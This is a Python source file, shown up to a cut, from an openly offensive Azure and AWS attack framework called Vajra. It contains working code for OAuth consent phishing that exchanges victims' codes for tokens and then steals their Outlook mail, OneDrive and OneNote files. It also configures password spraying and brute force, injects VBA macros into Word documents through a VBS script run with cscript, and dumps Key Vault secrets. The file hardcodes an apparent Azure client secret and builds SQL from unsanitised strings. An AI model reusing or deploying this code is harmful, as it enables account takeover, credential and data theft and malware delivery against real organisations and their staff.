# Copyright (C) 2022 Raunak Parmar, @trouble1_raunak
# All rights reserved to Raunak Parmar

# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU General Public License as published by
# the Free Software Foundation, either version 3 of the License, or
# (at your option) any later version.

# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
# GNU General Public License for more details.

# You should have received a copy of the GNU General Public License
# along with this program. If not, see <http://www.gnu.org/licenses/>.

# This tool is meant for educational purposes only. 
# The creator takes no responsibility of any mis-use of this tool.

from sqlalchemy.sql.expression import false, true
from flask_login import current_user
from vajra import db, bcrypt, sqlite_used, DB_PATH, POSTGRES
from vajra.models import *
from sqlalchemy.sql import text
from vajra.azure.attacks.phishing import stealerAction, stealing
from vajra.azure.enumeration.azureAd import azureAdEnum
from vajra.azure.enumeration.azureAzService import  azureAzServiceEnum
from vajra.aws.enumeration.enumerate import startEnumerate
from vajra.aws.enumeration.function import get_client
from vajra.aws.enumeration.s3Scanner import s3ScannerEnum
import pandas as pd
import sqlite3 as sqlite
import psycopg2 as pg
import sys, os, threading, base64, json, jwt, time
from vajra.aws.enumeration.config_review  import startconfigReview
import requests, msal, re
import concurrent.futures


directory = os.path.dirname(os.path.realpath(__file__)) + "/tmp/"

class thread_with_trace(threading.Thread):
  def __init__(self, *args, **keywords):
    threading.Thread.__init__(self, *args, **keywords)
    self.killed = False
 
  def start(self):
    self.__run_backup = self.run
    self.run = self.__run     
    threading.Thread.start(self)
 
  def __run(self):
    sys.settrace(self.globaltrace)
    self.__run_backup()
    self.run = self.__run_backup
 
  def globaltrace(self, frame, event, arg):
    if event == 'call':
      return self.localtrace
    else:
      return None
 
  def localtrace(self, frame, event, arg):
    if self.killed:
      if event == 'line':
        raise SystemExit()
    return self.localtrace
 
  def kill(self):
    self.killed = True

def firstVisitDb(uuid):

    db.session.add_all([
        StealerConfig(uuid=uuid),
        sprayingConfig(uuid=uuid),
        bruteforceConfig(uuid=uuid),
        azureStorageAccountConfig(uuid=uuid),
        specificAttackStatus(uuid=uuid),
        AttackStatus(uuid=uuid, phishing="False", spraying="False", bruteforce="False"),
        enumerationStatus(uuid=uuid, userenum="False", subdomain="False", azureAdEnum="False")
        ]
    )
    db.session.commit()


def getPhishUrl(uuid):
    return stealing.getPhishLink(uuid)


def getAttackStatus(attackName):
    try:
        if attackName == "spraying":
            return AttackStatus.query.filter_by(uuid=current_user.id).first().spraying
        elif attackName == "phishing":       
            return AttackStatus.query.filter_by(uuid=current_user.id).first().phishing
        elif attackName == "bruteforce":       
            return AttackStatus.query.filter_by(uuid=current_user.id).first().bruteforce
    except Exception as e:
        return "False"

def insertsubdomainlist(form):
    enumerationdata.query.filter_by(uuid=current_user.id).delete()
    db.session.commit()
    for word in (form.dnsList.data).splitlines():
        wordlist = enumerationdata(uuid=current_user.id, subdomainWordlist = word)
        db.session.add(wordlist)
    db.session.commit()

def getEnumerationStatus(enumName):
    try:
        if enumName == "userenum":
            return enumerationStatus.query.filter_by(uuid=current_user.id).first().userenum
        if enumName == "subdomain":
            return enumerationStatus.query.filter_by(uuid=current_user.id).first().subdomain
            
    except Exception as e:
        return "False"    


class stolenData():
    def getOnedrive():
        return OneDrive.query.filter_by(uuid=current_user.id).count()

    def getOneDriveFiles():
        return OneDrive.query.with_entities(OneDrive.filename).filter_by(uuid= current_user.id).order_by(OneDrive.filename.desc()).limit(2).all()

    def getOutlook():
        return Outlook.query.filter_by(uuid=current_user.id).count()

    def getOutlookSubject():
        return Outlook.query.with_entities(Outlook.Subject).filter_by(uuid= current_user.id).order_by(Outlook.Subject.desc()).limit(2).all()

    def getAttachments():
        return Attachments.query.filter_by(uuid=current_user.id).count()

    def getOneNote():
        return OneNote.query.filter_by(uuid=current_user.id).count()   

    def getOneNoteFiles():
        return OneNote.query.with_entities(OneNote.filename).filter_by(uuid= current_user.id).limit(2).all()

    def getAllusers():
        return Allusers.query.with_entities(Allusers.userPrincipalName).filter_by(uuid= current_user.id).count()

    def getAllvictims():
        return Allusers.query.filter_by(uuid= current_user.id).limit(2).all()

    def getTotalvictims():
        return Allusers.query.filter_by(uuid= current_user.id).count()

    def getVisitors():
        return Visitors.query.with_entities(Visitors.ip, Visitors.uuid).filter_by(uuid=current_user.id).distinct().count()

    def getAzAPIcount():
        return Admin.query.filter_by(id=current_user.id).first().azureUsage

def enumeratedData(victim):
    class get():
        azureAdGroupData = azureAdEnumeratedGroups.query.filter_by(uuid=current_user.id, victim=victim).limit(1000).all()
        azureAdUsersData = azureAdEnumeratedUsers.query.filter_by(uuid=current_user.id, victim=victim).order_by(azureAdEnumeratedUsers.roles.desc(), azureAdEnumeratedUsers.usersGroups.desc()).limit(1000).all()
        azureAdDeviceData = azureAdEnumeratedDevices.query.filter_by(uuid=current_user.id, victim=victim).limit(1000).all()
        azureAdAdminusers = azureAdEnumeratedAdmins.query.filter_by(uuid=current_user.id, victim=victim).limit(1000).all()
        azureAdCustomDirectoryRoles = azureAdEnumeratedCustomDirectoryRoles.query.filter_by(uuid=current_user.id, victim=victim).limit(1000).all()
        azureAdApplications = azureAdEnumeratedApplications.query.filter_by(uuid=current_user.id, victim=victim).order_by(azureAdEnumeratedApplications.appRoles.desc()).all()
        azureAdServicePrinciple = azureAdEnumeratedServicePrinciple.query.filter_by(uuid=current_user.id, victim=victim).order_by(azureAdEnumeratedServicePrinciple.roles.desc()).all()
        azureAdConditionalAccessPolicy = azureAdEnumeratedConditionalAccessPolicy.query.filter_by(uuid=current_user.id, victim=victim).limit(1000).all()
        azureAdUserProfile = azureAdEnumeratedUserProfile.query.filter_by(uuid=current_user.id, victim=victim).first()

    return(get)

def insertAdminConfig(form):
    admin = Admin.query.filter_by(id=current_user.id).first()
    admin.username = form.username.data
    admin.enableIp = form.enableIp.data
    admin.ips = form.ips.data
    admin.theme = form.theme.data
    if form.new_password.data:
        admin.password = bcrypt.generate_password_hash(form.new_password.data).decode('utf-8')

    db.session.commit()


def insertStealerConfig(form, macros):
    StealerConfig.query.filter_by(uuid = current_user.id).delete()
    db.session.commit()
    stealAll, victimsColleague, oneDrive, oneNote, outlook, noStealing, macroInjection = "", "","","","","", ""
    if form.stealAll.data:
        stealAll = "checked"
    if form.victimsColleague.data:
        victimsColleague = "checked"
    if form.oneDrive.data:
        oneDrive = "checked"
    if form.oneNote.data:
        oneNote = "checked"
    if form.outlook.data:
        outlook = "checked"
    if form.noStealing.data:
        noStealing = "checked"
    if form.macroInjection.data:
        macroInjection = "checked"

    clientID = form.clientId.data
    clientSecret = form.clientSecret.data
    redirectUrl = form.redirectUrl.data
    redirectNext = form.redirectUrlNext.data
    extension = form.extension.data
    delay = form.delay.data
    phishUrl = stealing.createPhishLink(clientID, redirectUrl)

    insetConfig = StealerConfig(uuid=current_user.id,
                                client_id=clientID, 
                                client_secret=clientSecret,
                                redirect_url=redirectUrl,
                                redirect_after_stealing=redirectNext,
                                macros=macros,
                                extension=extension, 
                                delay=delay,
                                phishUrl=phishUrl,
                                stealAll=stealAll,
                                victimsColleague=victimsColleague,
                                oneDrive=oneDrive,
                                oneNote=oneNote,
                                outlook=outlook,
                                noStealing=noStealing,
                                macroInjection=macroInjection,
                                )

    db.session.add(insetConfig)
    db.session.commit()

def insertSprayingConfig(form, file):
    if file != b'':
        victimslist = file.decode("utf-8")
        db.session.query(AddedVictims).filter_by(uuid = current_user.id).delete()
        for email in victimslist.splitlines():
            try:
                db.session.add(AddedVictims(uuid=current_user.id, userPrincipalName=email))
            except:
                pass    


    password, customVictims, advanceSpray = "", "", ""
    if form.password.data:
        password = form.password.data

    if form.customVictims.data:
        customVictims = "checked"

    if form.advanceSpray.data:
        advanceSpray = "checked"        
    

    db.session.query(sprayingConfig).filter_by(uuid = current_user.id).delete()
    db.session.add(sprayingConfig(uuid=current_user.id, customVictims=customVictims,advanceSpray=advanceSpray, password=password))
    db.session.commit()


def insertUserEnum(list, file):
    emails = list +"\r\n" + file.decode("utf-8")
    ForUserEnum.query.filter_by(uuid = current_user.id).delete()
    db.session.commit()
    for email in emails.splitlines():
        try:            
            db.session.add(ForUserEnum(uuid=current_user.id, emails=email))
        except Exception as e:
            print(e)

    db.session.commit()    
 

def insertBruteforceConfig(form):
    userList, passList = "", ""
    userList = form.usernameList.data
    passList = form.passwordList.data
    bruteforceConfig.query.filter_by(uuid = current_user.id).delete()
    db.session.commit()
    db.session.rollback()
    if form.usernameListFile.data:
        userList = userList + "\r\n" +form.usernameListFile.data.read().decode("utf-8")

    for username in userList.splitlines():
        try:

            db.session.add(bruteforceConfig(uuid=current_user.id, usernames=username))
            db.session.commit()
            db.session.rollback()

        except Exception as e:
            print(e)
            pass

    if form.passwordListFile.data:
        passList = passList + "\r\n" + form.passwordListFile.data.read().decode("utf-8")
    
    for password in passList.splitlines():
        try:
            
            db.session.add(bruteforceConfig(uuid=current_user.id, passwords=password))
            db.session.commit()
            db.session.rollback()
        except:
            pass
    


def getTokenFromCode(uuid, code):
    
    class getStealConfig():
        config = StealerConfig.query.filter_by(uuid=uuid).first()
        CLIENTID = config.client_id
        CLIENTSECRET =  config.client_secret
        REDIRECTURL = config.redirect_url

    tokenResponse = stealing.getTokens(code, getStealConfig) # use code to get access and refresh tokens
    stealing.insertToken(uuid, tokenResponse, getStealConfig)      # insert refresh token and others in tokens table
    username = tokenResponse['userId']
    return username

def deleteVictimData(username):
    Outlook.query.filter_by(username = username).delete()
    OneDrive.query.filter_by(username = username).delete()
    OneNote.query.filter_by(username = username).delete()
    Token.query.filter_by(username = username).delete()
    db.session.commit()
    
def getDefaultPhishingConfig(uuid):
    class default():
        config = StealerConfig.query.filter_by(uuid=uuid).first()
        clientId = config.client_id
        clientSecret = config.client_secret
        redirectUrl = config.redirect_url
        redirectUrlNext = config.redirect_after_stealing
        macros = config.macros
        extension = config.extension
        delay = config.delay
        if delay == "":
            delay = 0
        stealAll = config.stealAll
        victimsColleague = config.victimsColleague
        oneDrive = config.oneDrive
        oneNote = config.oneNote
        outlook = config.outlook
        noStealing = config.noStealing
        macroInjection = config.macroInjection

    return(default)    

def startStealing(uuid, username):
    log = (f'<br><span style="color:yellow">[+] {username} incoming!</span>')
    db.session.add(phishingLogs(uuid=uuid, message=log))
    db.session.commit()
    accessToken = stealerAction.getAccessToken(uuid, username)
    config = StealerConfig.query.filter_by(uuid=uuid).first()
    
    if config.noStealing != "checked" or config.stealAll == "checked":
        if config.victimsColleague == "checked" or config.stealAll == "checked":
            threading.Thread(target=stealing.listusers, args=(uuid, accessToken, username)).start()

        if config.outlook == "checked" or config.stealAll == "checked":            
            threading.Thread(target=stealing.outlook, args=(uuid, accessToken, username, "/me/mailfolders/inbox/messages?$top=300")).start()

        if config.oneDrive == "checked" or config.stealAll == "checked":
            threading.Thread(target=stealing.oneDrive, args=(uuid, accessToken, username, getDefaultPhishingConfig(uuid))).start()

        if config.oneNote == "checked" or config.stealAll == "checked":
            threading.Thread(target=stealing.oneNote, args=(uuid, accessToken, username, getDefaultPhishingConfig(uuid))).start()

def stealDuringPhish(uuid, code):
    try:
        username = getTokenFromCode(uuid, code)
        startStealing(uuid, username)
    except Exception as e:
        print(e)
        pass

def reStealingVictim(uuid, username):
    startStealing(uuid, username)


def getNewToken(username):
    accessToken = stealerAction.getAccessToken(current_user.id, username)
    return accessToken
    
def replaceOneDriveFile(uuid, username, id, name, content):
    return stealerAction.replaceOneDriveFile(uuid, username, id, name, content)

def deleteOneDriveFile(uuid, username, id):
    return stealerAction.deleteOneDriveFile(uuid, username, id)

def downloadfile(file, b64):
    try:
        os.stat(directory)
    except:
        os.mkdir(directory)

    data = file[0][0]
    path = directory + file[0][1]
    if b64 == true:
        data     = base64.b64decode(data)
        with open(path, "wb") as binary_file:
            binary_file.write(data)      
    else:
        f = open(path, "w")
        f.write(data)
        f.close()
    
    return path

def startAzureAdEnumeration(form):
    username = form.username.data
    password = form.password.data
    accessToken = form.accessToken.data
    
    if username != "" and password != "":
        if is_user_principal_name_or_service_principal_client(username) == "user":
            tenantId = getTenantId(username)
            if "Error" in tenantId:
                return "error", "Invalid username"
            
            res = azureAdEnum.enumCred(current_user.id, username, password, tenantId)
            return res
        elif is_user_principal_name_or_service_principal_client(username) == "sp":
            tenantId = form.tenantId.data
            if tenantId == False or tenantId == "":
                return "error", "TenantId was not mentioned!"
            res = azureAdEnum.enumSP(current_user.id, username, password, tenantId)
            return res

    elif accessToken != "":
        try:
            try:
                username = jwt.decode(accessToken, options={"verify_signature": False})["upn"]
            except:
                username = jwt.decode(accessToken, options={"verify_signature": False})["oid"]
        except:
            return "error", "Invaild Token Found!"

        res = azureAdEnum.enumToken(current_user.id, accessToken, username)
        return res

    return "warning", "Invalid Credentials or Access Token not found!"

def is_user_principal_name_or_service_principal_client(s):
    # Service Principal Client format: <guid>
    sp_client_pattern = r'^[0-9a-f]{8}-([0-9a-f]{4}-){3}[0-9a-f]{12}$'

    if "@" in  s:
        return "user"
    elif re.match(sp_client_pattern, s):
        return "sp"
    else:
        return False
    
def startAzServiceEnumeration(form):
    username = form.username.data
    password = form.password.data
    accessTokenARM = form.accessTokenARM.data
    accessTokenVault = form.accessTokenVault.data
    
    if username != "" and password != "":
        if is_user_principal_name_or_service_principal_client(username) == "user":
            tenantId = getTenantId(username)
            
            if "Error" in tenantId:
                
                return "error", "Invalid username"
            
            res = azureAzServiceEnum.enumCred(current_user.id, username, password, tenantId)
            return res
        elif is_user_principal_name_or_service_principal_client(username) == "sp":
            tenantId = form.tenantId.data
            res = azureAzServiceEnum.enumSP(current_user.id, username, password, tenantId)
            return res

    elif accessTokenARM != "":
        try:
            try:
                username = jwt.decode(accessTokenARM, options={"verify_signature": False})["upn"]
            except:
                try:
                    username = jwt.decode(accessTokenARM, options={"verify_signature": False})["xms_mirid"].split("/")[-1]
                except:
                    username = jwt.decode(accessTokenARM, options={"verify_signature": False})["appid"]
        except:
            
            return "error", "Invaild Token Found!"           
        res = azureAzServiceEnum.enumToken(current_user.id, accessTokenARM, accessTokenVault, username)
        return res
        
    return "warning", "Invalid Credentials or Access Token not found!"

def getPath(type, id):

    if type == "attachment":
        Attachments = db.engine.execute(text("Select data, filename victim from Attachments where id = :id and uuid= :uuid"),uuid=current_user.id, id=id).fetchall()
        return downloadfile(Attachments, true)

    if type == "oneDrive":
        oneDrive = db.engine.execute(text("Select data, filename username from one_drive where id = :id and uuid= :uuid"),uuid=current_user.id, id=id).fetchall()
        return downloadfile(oneDrive, true)

    if type == "oneNote":
        oneNote = db.engine.execute(text("Select data, filename username from one_note where id = :id and uuid= :uuid"),uuid=current_user.id, id=id).fetchall()
        return downloadfile(oneNote, false)

def downloadBruteforce(type):
    if sqlite_used == True:
        engine = sqlite.connect(DB_PATH)
    else:
        engine = pg.connect(POSTGRES)

    if type == "config":
        path = directory + "bruteforce_configuration.xlsx"
        sh = pd.read_sql_query(f"select * from bruteforce_config where uuid = '{current_user.id}'", con=engine)
        with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
            sh.to_excel(writer, sheet_name='Bruteforce Config', index=False)

        return path

    if type == "results":
        path = directory + "bruteforce_results.xlsx"
        sh = pd.read_sql_query(f"select * from bruteforce_result where uuid = '{current_user.id}'", con=engine)
        with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
            sh.to_excel(writer, sheet_name='Bruteforce Results', index=False)
        
        return path        

def downloadSpraying(type):
    if sqlite_used == True:
        engine = sqlite.connect(DB_PATH)
    else:
        engine = pg.connect(POSTGRES)

    if type == "addedemails":
        path = directory + "spraying_configuration.xlsx"
        sh = pd.read_sql_query(f"select * from added_victims where uuid = '{current_user.id}'", con=engine)
        with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
            sh.to_excel(writer, sheet_name='Added Victims', index=False)

        return path
    
    if type == "results":
        path = directory + "spraying_results.xlsx"
        sh = pd.read_sql_query(f"select * from spraying_result where uuid = '{current_user.id}'", con=engine)
        
        # Create Excel writer
        with pd.ExcelWriter(path) as writer:  
            sh.to_excel(writer, sheet_name='Spraying Result', index=False)

        return path
   
    
def downloadUserenum():
    if sqlite_used == True:
        engine = sqlite.connect(DB_PATH)
    else:
        engine = pg.connect(POSTGRES)
    path = directory + "valid_emails.xlsx"

    sh = pd.read_sql_query(f"select * from valid_emails where uuid = '{current_user.id}'", con=engine)
    with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
        sh.to_excel(writer, sheet_name='Valid Mails', index=False)
    
    return path

def downloadSubdomainEnum():
    if sqlite_used == True:
        engine = sqlite.connect(DB_PATH)
    else:
        engine = pg.connect(POSTGRES)
    path = directory + "valid_subdomains.xlsx"
    
    sh = pd.read_sql_query(f"SELECT * FROM enumeration_results where uuid = '{current_user.id}'", con=engine)
    with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
        sh.to_excel(writer, sheet_name='Valid Subdomains', index=False)
    
    return path
 
def victimsDownload(type):
    if sqlite_used == True:
        engine = sqlite.connect(DB_PATH)
    else:
        engine = pg.connect(POSTGRES)

    if type == "more":
        path = directory + "more_victims.xlsx"
        sh = pd.read_sql_query(f"select * from allusers where uuid = '{current_user.id}'", con=engine)
        with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
            sh.to_excel(writer, sheet_name='All users', index=False)
        return path

    elif type == "phished":
        path = directory + "phished_victims.xlsx"
        sh = pd.read_sql_query(f"select * from token where uuid = '{current_user.id}'", con=engine)
        with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
            sh.to_excel(writer, sheet_name='Phished Users', index=False)

        return path

from vajra import engine

def downloadEnumeratedData(victim):
    path = directory + "Azure_AD_Enumerated_data.xlsx"
    uuid = current_user.id
    victim_value = victim
    sql_query1 = f"SELECT * FROM azure_ad_enumerated_user_profile WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh1 = pd.read_sql_query(sql_query1, engine)

    sql_query2 = f"SELECT * FROM azure_ad_enumerated_users WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh2 = pd.read_sql_query(sql_query2, engine)

    sql_query3 = f"SELECT * FROM azure_ad_enumerated_groups WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh3 = pd.read_sql_query(sql_query3, engine)

    sql_query4 = f"SELECT * FROM azure_ad_enumerated_group_members WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh4 = pd.read_sql_query(sql_query4, engine)

    sql_query5 = f"SELECT * FROM azure_ad_enumerated_devices WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh5 = pd.read_sql_query(sql_query5, engine)

    sql_query6 = f"SELECT * FROM azure_ad_enumerated_admins WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh6 = pd.read_sql_query(sql_query6, engine)

    sql_query7 = f"SELECT * FROM azure_ad_enumerated_custom_directory_roles WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh7 = pd.read_sql_query(sql_query7, engine)

    sql_query8 = f"SELECT * FROM azure_ad_enumerated_applications WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh8 = pd.read_sql_query(sql_query8, engine)

    sql_query9 = f"SELECT * FROM azure_ad_enumerated_service_principle WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh9 = pd.read_sql_query(sql_query9, engine)

    sql_query10 = f"SELECT * FROM azure_ad_enumerated_conditional_access_policy WHERE uuid = '{uuid}' AND victim = '{victim_value}'"
    sh10 = pd.read_sql_query(sql_query10, engine)
    
    with pd.ExcelWriter(path) as writer:  
        sh1.to_excel(writer, sheet_name='Profile', index=False)
        sh2.to_excel(writer, sheet_name='Users', index=False)
        sh3.to_excel(writer, sheet_name='Groups', index=False)
        sh4.to_excel(writer, sheet_name='Group Members', index=False)
        sh5.to_excel(writer, sheet_name='Devices', index=False)
        sh6.to_excel(writer, sheet_name='Admin Users', index=False)
        sh7.to_excel(writer, sheet_name='Custom Directory Roles', index=False)
        sh8.to_excel(writer, sheet_name='App Registrations', index=False)
        sh9.to_excel(writer, sheet_name='Service Principles', index=False)
        sh10.to_excel(writer, sheet_name='Conditional Access Policy', index=False)
        
    return path
    


def createmacrosDoc(name, path):
    macros = StealerConfig.query.filter_by(uuid=current_user.id).first().macros
    macrosPath = path + "\\macros.txt"
    open(macrosPath, 'wb').write(macros)
    vbs = '''
            Dim wdApp
            Set wdApp = CreateObject("Word.Application")
            Set wdDoc = wdApp.Documents.Open("[docxfile]")
            Set xlmodule = wdDoc.VBProject.VBComponents.Add( 1 )
            xlmodule.CodeModule.AddFromFile "[macros]"
            wdDoc.SaveAs "[output]", 0
            wdDoc.Save
            wdDoc.Close
            wdApp.Quit
        '''

    output = name.replace(".docx", ".doc")
    vbs = vbs.replace("[docxfile]", path + name)
    vbs = vbs.replace("[macros]", macrosPath)
    vbs = vbs.replace("[output]", path + output)
    
    tmpFile = path + "\\temp.vbs"
    f = open(tmpFile, "w")
    f.write(vbs)
    f.close()
    os.popen("cscript " + tmpFile)
        
    try:
        content = open(path + name, "r", errors='ignore').read()
    except Exception as e:
        print(e)
        return false

    return content
           

def insert_storage_accounts_config(form):
    config = azureStorageAccountConfig.query.filter_by(uuid=current_user.id).first()
    config.commonWord = form.commonWord.data
    config.permutations = form.permutations.data

    db.session.commit()

def downloadspecificStorageResults():

    if sqlite_used == True:
        engine = sqlite.connect(DB_PATH)
    else:
        engine = pg.connect(POSTGRES)

    path = directory + "Public_Storage_Account_Files.xlsx"
    
    sh1 = pd.read_sql_query(f"select valid from specific_attack_storage_results where uuid = '{current_user.id}' ", con=engine)
    
    with pd.ExcelWriter(path, engine_kwargs={'options': {'strings_to_urls': False}}) as writer:  
        sh1.to_excel(writer, sheet_name='Profile', index=False)

    return path

def get_secret_value(item_type, item_name, headers, key_vault_url):
    item_url = f"{key_vault_url}/{item_type}/{item_name}?api-version=7.2"
    item_response = requests.get(item_url, headers=headers)
    if item_response.status_code == 200:
        return item_response.json()["value"]
    else:
        return None

def get_all_secrets(key_vault_url, headers):
    secrets, keys, certificates = [], [], []
    
    # Retrieve a list of all secrets
    secrets_url = f"{key_vault_url}/secrets?api-version=7.2"
    secrets_response = requests.get(secrets_url, headers=headers)
    if secrets_response.status_code == 200:
        secrets_json = secrets_response.json()

        # Define a thread pool executor to run the requests in parallel
        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            # Submit each secret value request to the executor and save the Future object
            secret_futures = {executor.submit(get_secret_value, "secrets", s["id"].split("/")[-1], headers, key_vault_url): s for s in secrets_json["value"]}

            # Retrieve the results from the Future objects and save them to the secrets list
            for future in concurrent.futures.as_completed(secret_futures):
                secret = secret_futures[future]
                secret_name = secret["id"].split("/")[-1]
                secret_value = future.result()
                secrets.append({secret_name:secret_value})

    results = {"secrets": secrets, "keys":keys, "certificates":certificates}
    return results

def listKeyVaults(uuid, token, vaultName):

    # Define the Key Vault URL and the API version
    key_vault_url = f"https://{vaultName}.vault.azure.net/"

    # Set up the authentication headers
    headers = {"Authorization": "Bearer {}".format(token)}

    # Call the function to retrieve the list of secrets, keys, and certificates
    secrets_list = get_all_secrets(key_vault_url, headers)

    # Save the list to a JSON object
    #secrets_json = json.dumps(secrets_list)

    data_dict = secrets_list

    # Create the HTML table string
    table_html = '<table class="table table-hover table-bordered table-dark mb-0">\n'
#        table_html += '<thead><tr><th>Secrets</th><th>Keys</th><th>Certificates</th></tr></thead>\n'
    table_html += '<thead><tr><th>Secrets</th></tr></thead>\n'
    table_html += '<tbody>'

    # Check if the "secrets" key has any items
    if data_dict.get("secrets"):
        for i in range(len(data_dict['secrets'])):
            table_html += '<tr>'
            table_html += f'<td>{list(data_dict["secrets"][i].keys())[0]}:<br><pre>{list(data_dict["secrets"][i].values())[0]}</pre></td>'

            table_html += '</tr>\n'
    else:
        table_html += '<tr><td colspan="3" style="white-space: pre-wrap;">No secrets found.</td></tr>\n'

    table_html += '</tbody></table>'

    # Print the HTML table
    db.session.add(azureSpecificKeyVault(uuid=uuid, vault_name=vaultName, secrets=table_html))
    db.session.commit()



def is_valid_domain(domain_name):
    domain_pattern = re.compile(r"^[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?(?:\.[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?)*$")
    return domain_pattern.match(domain_name) is not None

def getTenantId(email):
    match = re.search(r'@(\S+)', email)
    domain_name = match.group(1)
    
    if is_valid_domain(domain_name) == False:
        return "Error: Invalid Domain!"

    clientId = "0fa70af6-0dbd-4672-aa35-757b80563684"
    clientSecret = "Yz48Q~OgzNUSOdAoqzTiMHojFIXUCJJkGSLGddA4"
    tenantId = "acac3ab7-455f-42ee-83e3-6b334cb82746" 

    # Create an instance of the MSAL app
    app = msal.ConfidentialClientApplication(
        client_id=clientId,
        client_credential=clientSecret,
        authority=f"https://login.microsoftonline.com/{tenantId}"
    )

    # Acquire a token for the Microsoft Graph API
    result = None
    scopes = ["https://graph.microsoft.com/.default"]
    try:
        result = app.acquire_token_for_client(scopes=scopes)
    except msal.MsalError as error:
        return("Error acquiring token:", error)


    # Use the token to make an authenticated request to the Microsoft Graph API
    if result:
        access_token = result.get('access_token')
        url = f"https://graph.microsoft.com/beta/tenantRelationships/findTenantInformationByDomainName(domainName='{domain_name}')"
        r = requests.get(url, headers={"Authorization": f"Bearer {access_token}"})

        if r.status_code == 200:
            tenant_id = r.json()["tenantId"]
            return tenant_id
        else:
            error = r.json()["error"]["code"]
            if error == "Directory_ObjectNotFound":
                return("Error: Not Managed By Azure!")

def get_token_by_resource(tenant_id, username, password, resource):
        URL = f"https://login.microsoft.com/{tenant_id}/oauth2/token"
        DATA = {"resource": resource, 
                "client_id": "1b730954-1685-4b74-9bfd-dac224a7b894", 
                "grant_type": "password", 
                "username": username, 
                "password": password}

        response = requests.post(URL, data=DATA)
        return response.json()["access_token"];

def get_token(tenant_id, username, password):
        aadGraph_token = get_token_by_resource(tenant_id, username, password, "https://graph.windows.net")
        ms_Graph_token = get_token_by_resource(tenant_id, username, password, "https://graph.microsoft.com")
        arm_token = get_token_by_resource(tenant_id, username, password, "https://management.azure.com")
        
        print("monitor logg")
        tokens = {
            "ms_Graph_token": ms_Graph_token,
            "aadGraph_token": aadGraph_token,
            "arm_token": arm_token
            }

        return tokens
def rest_api(method, url, access_token, headers=None, data=None):
    if headers is None:
        headers = {}
    headers["Authorization"] = "Bearer {access_token}".format(access_token=access_token)

    # Send the API request
    if method == "POST":
        response = requests.post(url, headers=headers, json=data)
    elif method == "GET":
        response = requests.get(url, headers=headers)
    elif method == "PUT":
        response = requests.put(url, headers=headers, json=data)
    elif method == "DELETE":
        response = requests.delete(url, headers=headers)
    else:
        raise ValueError("Invalid method: {}".format(method))

    # Return the API response
    return response


def check_expired(jwt_token):
    decoded_token = jwt.decode(jwt_token, options={"verify_signature": False})
    if 'exp' in decoded_token:
        exp = decoded_token['exp']
        if exp < int(time.time()):
            return False
        elif exp-int(time.time()) <= 300:
            return False
        else:
            return True


def getAzureSubscriotionGraphicalview(username):
    azureUsersSubscription = azureEnumSubscriptions.query.filter_by(uuid=current_user.id, username=username).all()
    jsonData = []
    for subscription in azureUsersSubscription:
        subscriptionName = subscription.displayName + " - " + subscription.subscriptionId
        roles = azureEnumUserRoleAssignments.query.filter_by(uuid=current_user.id, victim=username, subscription=subscription.subscriptionId).order_by(azureEnumUserRoleAssignments.roleName.desc()).all()
        roledata = []
        for role in roles:
            roleName = role.roleName
            objectType = role.objectType
            userPrincipalName = role.userPrincipalName
            roleName = {roleName:{objectType:userPrincipalName}}
            roledata.append(roleName)
            #subscriptionName[roleName]
        #print(roledata)
        jsonData.append({subscriptionName:roledata})

    return 


##########################################------------AWS-------------------####################################################


def startAWSEnumeration(uuid, form):
    key = form.key.data
    secret = form.secret.data
    session = form.session.data
    jsonBody = form.json.data

    try:
        if jsonBody != "":
            metadata = json.loads(jsonBody)["Credentials"]
            key = metadata["AccessKeyId"]
            secret = metadata["SecretAccessKey"]
            session = metadata["SessionToken"]
    except:
        return "error", "Invalid Json"
    client = get_client(key, secret, session, 'sts', None)
    # Delete previous data
    try:
        Victim_user = client.get_caller_identity()
        victim = Victim_user["Arn"]
        userId = Victim_user["UserId"]
        awsIAMVictims.query.filter_by(uuid=uuid, victim=victim).delete()
        awsIAMUsers.query.filter_by(uuid=uuid, victim=victim).delete()
        awsIAMGroups.query.filter_by(uuid=uuid, victim=victim).delete()
        awsEc2.query.filter_by(uuid=uuid, victim=victim).delete()
        awsIAMRolePolicies.query.filter_by(uuid=uuid, victim=victim).delete()
        awsCognitoUserPool.query.filter_by(uuid=uuid, victim=victim).delete()
        awsS3.query.filter_by(uuid=uuid, victim=victim).delete()
        awsIAMPolicies.query.filter_by(uuid=uuid, victim=victim).delete()
        awsLambda.query.filter_by(uuid=uuid, victim=victim).delete()
        awsEC2SS.query.filter_by(uuid=uuid, victim=victim).delete()
        awsSecurityGroups.query.filter_by(uuid=uuid, victim=victim).delete()
        awsVPCs.query.filter_by(uuid=uuid, victim=victim).delete()
        awsRoute53.query.filter_by(uuid=uuid, victim=victim).delete()
        awsECR.query.filter_by(uuid=uuid, victim=victim).delete()
        awsEKS.query.filter_by(uuid=uuid, victim=victim).delete()
        awsECS.query.filter_by(uuid=uuid, victim=victim).delete()
        awsCloudFront.query.filter_by(uuid=uuid, victim=victim).delete()
        awsStorageGateway.query.filter_by(uuid=uuid, victim=victim).delete()
        awsEFS.query.filter_by(uuid=uuid, victim=victim).delete()
